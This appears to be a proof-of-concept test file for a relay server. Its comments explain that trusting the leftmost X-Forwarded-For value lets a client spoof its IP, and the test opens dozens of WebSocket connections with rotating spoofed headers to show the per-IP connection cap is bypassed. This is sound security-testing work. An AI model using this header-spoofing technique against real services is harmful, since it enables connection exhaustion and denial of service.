// PoC: with `--behind-proxy` (trustProxy), the relay derives the client IP from the LEFTMOST value of
// the X-Forwarded-For header:
//
//   const ip = (trustProxy && String(req.headers["x-forwarded-for"] ?? "").split(",")[0].trim()) || req.socket.remoteAddress;
//
// The leftmost XFF entry is whatever the *client* put there; a real proxy appends the true client IP
// on the RIGHT. So the per-IP connection cap (MAX_CONNECTIONS_PER_IP = 20) keys on a fully
// attacker-controlled string. By sending a different XFF on every connection, one host opens an
// unbounded number of connections from a single real address, defeating the only per-client limit
// and enabling connection/socket exhaustion and unlimited 120/min event buckets (one per socket).
import { test } from "node:test";
import assert from "node:assert/strict";
import ws from "ws";
import { startRelay } from "../../src/relay/server.mjs";

const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const conn = (url, xff) => { const c = new ws(url, xff ? { headers: { "x-forwarded-for": xff } } : {}); c.on("error", () => {}); return c; };
const alive = (cs) => cs.filter((c) => c.readyState === 1).length;

test("rotating a spoofed X-Forwarded-For bypasses the per-IP connection cap under --behind-proxy", async () => {
  const relay = await startRelay({ port: 0, trustProxy: true });
  try {
    const CAP = 20;
    // Baseline: with ONE XFF value the cap holds.
    const same = Array.from({ length: CAP + 15 }, () => conn(relay.url, "7.7.7.7"));
    await wait(600);
    assert.equal(alive(same), CAP, `same XFF should cap at ${CAP}, got ${alive(same)}`);

    // Attack: a fresh spoofed XFF per connection — all from the same real socket — all survive.
    const spoof = Array.from({ length: CAP + 40 }, (_, i) => conn(relay.url, `203.0.113.${i}`));
    await wait(800);
    assert.equal(alive(spoof), CAP + 40, `every spoofed-XFF connection survives, got ${alive(spoof)}`);

    for (const c of [...same, ...spoof]) try { c.terminate(); } catch { /* */ }
  } finally {
    relay.close();
  }
});
